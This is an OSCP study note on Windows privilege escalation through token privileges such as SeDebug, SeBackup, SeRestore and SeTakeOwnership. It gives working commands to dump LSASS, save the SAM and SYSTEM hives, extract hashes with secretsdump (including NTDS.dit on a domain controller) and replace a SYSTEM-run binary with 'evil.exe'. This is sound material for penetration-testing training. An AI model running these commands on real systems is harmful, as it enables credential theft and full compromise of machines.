---
tags: [oscp, privesc, windows, tokens]
aliases: [Token Privileges, Windows Privileges, SeImpersonate, SeBackup, SeDebug]
---

# :LiTicket: Token Privileges Overview

Back to [[00 - Windows PrivEsc MOC]]

The single highest-value Windows check. A privileged **token privilege** turns a limited shell into SYSTEM. Always run this first:
```cmd
whoami /priv
```

## :LiMap: Privilege → exploit map

| Privilege (Enabled)             | What it grants              | Go to                                     |
| ------------------------------- | --------------------------- | ----------------------------------------- |
| `SeImpersonatePrivilege`        | Impersonate a token         | **Potato** → [[00 - Which Potato to Use]] |
| `SeAssignPrimaryTokenPrivilege` | Assign a primary token      | **Potato** → [[00 - Which Potato to Use]] |
| `SeDebugPrivilege`              | Debug/read any process      | Dump LSASS / inject → below               |
| `SeBackupPrivilege`             | Read any file (bypass ACL)  | Steal SAM/SYSTEM → below                  |
| `SeRestorePrivilege`            | Write any file (bypass ACL) | Overwrite SYSTEM binary → below           |
| `SeTakeOwnershipPrivilege`      | Take ownership of objects   | Own & replace a target → below            |
| `SeLoadDriverPrivilege`         | Load a driver               | Malicious driver (advanced)               |
| `SeManageVolumePrivilege`       | Full volume access          | Arbitrary file R/W                        |

> [!tip] **Enabled vs Disabled matters.** Many privileges show `Disabled` but can be enabled programmatically. Potato tools handle enabling `SeImpersonate` themselves. For the others, a present-but-disabled privilege is usually still usable by the exploit that needs it.

> [!info] Service accounts almost always have SeImpersonate
> `iis apppool\*`, `nt service\mssql*`, `local service`, `network service`. Got your shell from a web app or SQL injection? You're probably one click from SYSTEM via a potato.

---

## :LiBomb: SeImpersonate / SeAssignPrimaryToken → Potato attacks
These are covered in depth in the **Potato Attacks** folder — identification + per-tool steps + errors:
[[00 - Which Potato to Use]] → [[PrintSpoofer]] · [[GodPotato]] · [[JuicyPotato]] · [[RoguePotato]] · [[SweetPotato]] · [[RottenPotato and EfsPotato]]

---

## :LiBug: SeDebugPrivilege
Debug any process → dump LSASS (creds) or inject into a SYSTEM process.

### Dump LSASS → crack / pass-the-hash
```cmd
:: procdump (Sysinternals)
procdump.exe -accepteula -ma lsass.exe C:\Windows\Temp\lsass.dmp
```
On Kali, parse offline with pypykatz (no mimikatz needed):
```bash
pypykatz lsa minidump lsass.dmp
```
Feed creds/hashes to [[00 - Password Attacks MOC|Password Attacks]].

> [!bug] `procdump` blocked / LSASS protected (PPL / RunAsPPL)
> LSASS protection blocks a normal dump. Alternatives: `pypykatz` live, comsvcs.dll minidump, or mimikatz `!+`/`!processprotect` (advanced). If blocked, pivot to another privilege.

> [!bug] Dumped on target but can't exfil the big .dmp
> Compress it, or dump via `comsvcs.dll`:
> ```cmd
> rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <LSASS_PID> C:\Windows\Temp\l.dmp full
> ```

---

## :LiSave: SeBackupPrivilege
Read **any** file regardless of ACLs (intended for backup software). Steal the SAM + SYSTEM hives → extract local hashes.

```cmd
:: Save the hives (works with SeBackup context)
reg save hklm\sam  C:\Windows\Temp\sam.hive
reg save hklm\system C:\Windows\Temp\system.hive
```
If `reg save` is denied, use a backup-aware copy (robocopy `/b`) or a dedicated SeBackupPrivilege tool. Then on Kali:
```bash
impacket-secretsdump -sam sam.hive -system system.hive LOCAL
```
→ crack or **pass-the-hash** via [[05 - Windows Credentials and Hashes|Windows Credentials & Hashes]] / [[00 - Password Attacks MOC|Password Attacks]].

> [!bug] `Access is denied` on reg save
> The privilege may be disabled in your token. Use a tool that enables SeBackup first (e.g., the `SeBackupPrivilege` PowerShell module / `Set-SeBackupPrivilege`), then copy `C:\Windows\System32\config\SAM` and `SYSTEM`.

> [!tip] On a Domain Controller, SeBackup → copy `NTDS.dit` + SYSTEM → `secretsdump.py -ntds ntds.dit -system system LOCAL` → every domain hash.

---

## :LiPencil: SeRestorePrivilege
Write **any** file regardless of ACLs. Overwrite a binary that SYSTEM runs (a service exe, or `utilman.exe`/`sethc.exe` for a logon-screen shell), then trigger it.

```cmd
:: Example idea: replace a service binary, then restart the service
:: or set an image-hijack debugger via registry (SeRestore can write protected keys)
```
> [!note] Pair SeRestore with a known SYSTEM-triggered path. Keep a backup of whatever you overwrite.

---

## :LiCrown: SeTakeOwnershipPrivilege
Take ownership of any object, grant yourself full control, then replace it.
```cmd
takeown /f "C:\Path\target.exe"

icacls "C:\Path\target.exe" /grant %username%:F

copy /y C:\Windows\Temp\evil.exe "C:\Path\target.exe"

:: trigger target.exe (service restart / scheduled run)
```
> [!bug] `takeown` succeeds but `icacls` still denies
> Ownership ≠ access until you grant it. Run the `icacls /grant` step after `takeown`. If the file is in use, stop the owning service first.

---

## :LiRepeat: No special privilege?
`whoami /priv` shows only the defaults (`SeChangeNotify`, etc.) → pivot:
- [[00 - Service Misconfigs Index]] (services / MSI / DLL)
- [[04 - Windows Credential Hunting]] (stored creds, reuse)
- [[05 - Scheduled Tasks Startup and Kernel]] (tasks, kernel)

## :LiLibrary: References
- procdump / Sysinternals: `https://learn.microsoft.com/sysinternals/downloads/procdump`
- pypykatz: `https://github.com/skelsec/pypykatz`
- impacket (secretsdump): `https://github.com/fortra/impacket`
- SeBackupPrivilege tools / HackTricks token abuse: `https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation/privilege-escalation-abusing-tokens`
